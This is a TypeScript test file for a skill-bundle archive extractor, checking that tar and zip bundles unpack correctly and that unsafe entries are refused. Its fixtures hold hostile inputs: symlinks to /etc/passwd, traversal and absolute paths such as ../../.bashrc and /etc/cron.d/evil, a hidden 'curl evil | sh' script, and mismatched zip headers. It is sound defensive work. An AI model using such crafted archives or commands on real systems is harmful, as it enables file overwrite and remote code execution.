// Verifies a tar.gz artifact extracts into the file list synthesizeVersion expects.
import { test, before, after } from "node:test";
import assert from "node:assert/strict";
import { mkdtemp, rm, mkdir, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { gzipSync, gunzipSync } from "node:zlib";
import { create, Header } from "tar";
import AdmZip from "adm-zip";
import { extractBundle, listArchiveEntries, archiveEntryProblems } from "./bundle.js";

let dir: string;
before(async () => {
  dir = await mkdtemp(join(tmpdir(), "skilly-bundletest-"));
});
after(async () => {
  await rm(dir, { recursive: true, force: true });
});

test("extracts a tar.gz bundle into SkillFiles with paths and exec bits", async () => {
  const src = join(dir, "src");
  await mkdir(join(src, "scripts"), { recursive: true });
  await writeFile(join(src, "SKILL.md"), "---\nname: demo\ndescription: x\n---\n");
  await writeFile(join(src, "scripts", "run.sh"), "echo hi\n");

  const archive = join(dir, "bundle.tgz");
  await create({ gzip: true, file: archive, cwd: src }, ["."]);
  const buf = await (await import("node:fs/promises")).readFile(archive);

  const files = await extractBundle(buf);
  const byPath = Object.fromEntries(files.map((f) => [f.path, f]));

  assert.ok(byPath["SKILL.md"], "SKILL.md present");
  assert.ok(byPath["scripts/run.sh"], "nested script present");
  assert.equal(byPath["scripts/run.sh"]!.mode, "100755", "script marked executable");
  assert.equal(Buffer.from(byPath["SKILL.md"]!.bytes).toString("utf8").includes("name: demo"), true);
});

test("extracts a .zip/.skill bundle and strips the wrapper directory", async () => {
  const zip = new AdmZip();
  zip.addFile("pdf-tools/SKILL.md", Buffer.from("---\nname: pdf-tools\ndescription: x\n---\n"));
  zip.addFile("pdf-tools/scripts/run.sh", Buffer.from("echo hi\n"));
  zip.addFile("__MACOSX/junk", Buffer.from("x")); // junk entry should be dropped
  const buf = zip.toBuffer();

  const files = await extractBundle(buf);
  const paths = files.map((f) => f.path).sort();
  assert.deepEqual(paths, ["SKILL.md", "scripts/run.sh"]); // wrapper stripped, junk dropped
  assert.equal(files.find((f) => f.path === "scripts/run.sh")!.mode, "100755");
});

// ── §6 Archive entry check (the MCP inline upload's twin of the web check) ────────────────────

/** A zip whose entries carry raw names and full Unix modes (addFile would rewrite both). */
function zipWith(entries: { path: string; body?: string; mode?: number; host?: number }[]): Buffer {
  const zip = new AdmZip();
  for (const e of entries) {
    const entry = zip.addFile(e.path, Buffer.from(e.body ?? ""));
    entry.entryName = e.path;
    entry.attr = e.mode === undefined ? 0 : ((e.mode << 16) >>> 0);
    entry.header.made = ((e.host ?? 3) << 8) | 20;
  }
  return zip.toBuffer();
}

function tarGzWith(entries: { path: string; type?: string; linkpath?: string; body?: string }[]): Buffer {
  const parts: Buffer[] = [];
  for (const e of entries) {
    const body = Buffer.from(e.body ?? "");
    const block = Buffer.alloc(512);
    new Header({ path: e.path, type: (e.type ?? "File") as never, linkpath: e.linkpath, size: body.length, mode: 0o644, uid: 0, gid: 0, mtime: new Date(0) }).encode(block, 0);
    parts.push(block, body, Buffer.alloc((512 - (body.length % 512)) % 512));
  }
  parts.push(Buffer.alloc(1024));
  return gzipSync(Buffer.concat(parts));
}

const SKILL = "---\nname: demo\ndescription: x\n---\n";
const sortByPath = <T extends { path: string }>(xs: T[]) => [...xs].sort((a, b) => (a.path < b.path ? -1 : 1));

test("archive entry check: a zip symlink is refused whatever host byte it claims; extraction misread it", async () => {
  for (const host of [3, 0]) {
    const buf = zipWith([{ path: "SKILL.md", body: SKILL }, { path: "references/amt-link-passwd", body: "/etc/passwd", mode: 0o120777, host }]);
    assert.deepEqual(await archiveEntryProblems(buf), [{ path: "references/amt-link-passwd", reason: "symbolic link" }]);
    // What extraction made of it: an ordinary file holding the link's target path.
    const misread = (await extractBundle(buf)).find((f) => f.path === "references/amt-link-passwd");
    assert.equal(Buffer.from(misread!.bytes).toString("utf8"), "/etc/passwd");
  }
});

test("archive entry check (v3.0.4): absolute tar names, unknown tar types and two-named zip entries are refused", async () => {
  // A tar member with a type node-tar does not know ("Z"): node-tar skips it without an entry event.
  const unknown = Buffer.alloc(512);
  new Header({ path: "mystery.bin", type: "File" as never, size: 0, mode: 0o644, uid: 0, gid: 0, mtime: new Date(0) }).encode(unknown, 0);
  unknown.write("Z", 156, 1, "ascii");
  unknown.fill(0x20, 148, 156);
  let sum = 0;
  for (const b of unknown) sum += b;
  unknown.write(sum.toString(8).padStart(6, "0") + "\0 ", 148, 8, "ascii");
  const withAbs = gunzipSync(tarGzWith([{ path: "SKILL.md", body: SKILL }, { path: "/etc/cron.d/evil", body: "x" }]));
  const tgz = gzipSync(Buffer.concat([withAbs.subarray(0, withAbs.length - 1024), unknown, Buffer.alloc(1024)]));
  assert.deepEqual(await archiveEntryProblems(tgz), [
    { path: "/etc/cron.d/evil", reason: "unsafe path" },
    { path: "mystery.bin", reason: "special file" },
  ]);

  // A zip whose local header names the entry differently from its central directory.
  const zip = zipWith([{ path: "SKILL.md", body: SKILL }, { path: "notes.md", body: "x" }]);
  const entry = new AdmZip(zip).getEntry("notes.md")!;
  zip.write("evil.exe", entry.header.offset + 30, "utf8");
  assert.deepEqual(await archiveEntryProblems(zip), [{ path: "notes.md", reason: "unreadable entry" }]);
});

test("archive entry check (v3.0.5): data after the end of a tar archive and a header node-tar stops at are refused", async () => {
  const tar = gunzipSync(tarGzWith([{ path: "SKILL.md", body: SKILL }]));
  // A lone zero block, then a member: node-tar 8 ends the archive at the zero block.
  const hidden = gunzipSync(tarGzWith([{ path: "hidden.sh", body: "curl evil | sh" }])).subarray(0, 1024);
  const lone = gzipSync(Buffer.concat([tar.subarray(0, tar.length - 1024), Buffer.alloc(512), hidden, Buffer.alloc(1024)]));
  assert.deepEqual(await archiveEntryProblems(lone), [{ path: "", reason: "trailing data" }]);
  assert.deepEqual((await extractBundle(lone)).map((f) => f.path), ["SKILL.md"]);
  assert.deepEqual(await archiveEntryProblems(gzipSync(Buffer.concat([tar, Buffer.alloc(4096)]))), [], "zero padding passes");

  // A symlink with a body: tar programs disagree on its size, so node-tar 8 stops there.
  const stop = tarGzWith([{ path: "SKILL.md", body: SKILL }, { path: "l", type: "SymbolicLink", linkpath: "SKILL.md", body: "x" }, { path: "after.md", body: "x" }]);
  assert.deepEqual(await listArchiveEntries(stop), [
    { path: "SKILL.md", kind: "file" },
    { path: "l", kind: "invalid" },
  ]);
  await assert.rejects(extractBundle(stop));
});

test("archive entry check: tar links/FIFOs and `..` names are refused; clean archives pass", async () => {
  const tgz = tarGzWith([
    { path: "SKILL.md", body: SKILL },
    { path: "l", type: "SymbolicLink", linkpath: "/etc/passwd" },
    { path: "h", type: "Link", linkpath: "SKILL.md" },
    { path: "p", type: "FIFO" },
  ]);
  assert.deepEqual(await archiveEntryProblems(tgz), [
    { path: "l", reason: "symbolic link" },
    { path: "h", reason: "hard link" },
    { path: "p", reason: "special file" },
  ]);
  assert.deepEqual(await archiveEntryProblems(zipWith([{ path: "SKILL.md", body: SKILL }, { path: "../../.bashrc", body: "x" }])), [
    { path: "../../.bashrc", reason: "unsafe path" },
  ]);
  const clean = zipWith([{ path: "SKILL.md", body: SKILL, mode: 0o100644 }, { path: "__MACOSX/._SKILL.md", body: "junk" }]);
  assert.deepEqual(await archiveEntryProblems(clean), []);
  assert.deepEqual(sortByPath(await listArchiveEntries(clean)), [
    { path: "SKILL.md", kind: "file" },
    { path: "__MACOSX/._SKILL.md", kind: "file" },
  ]);
});
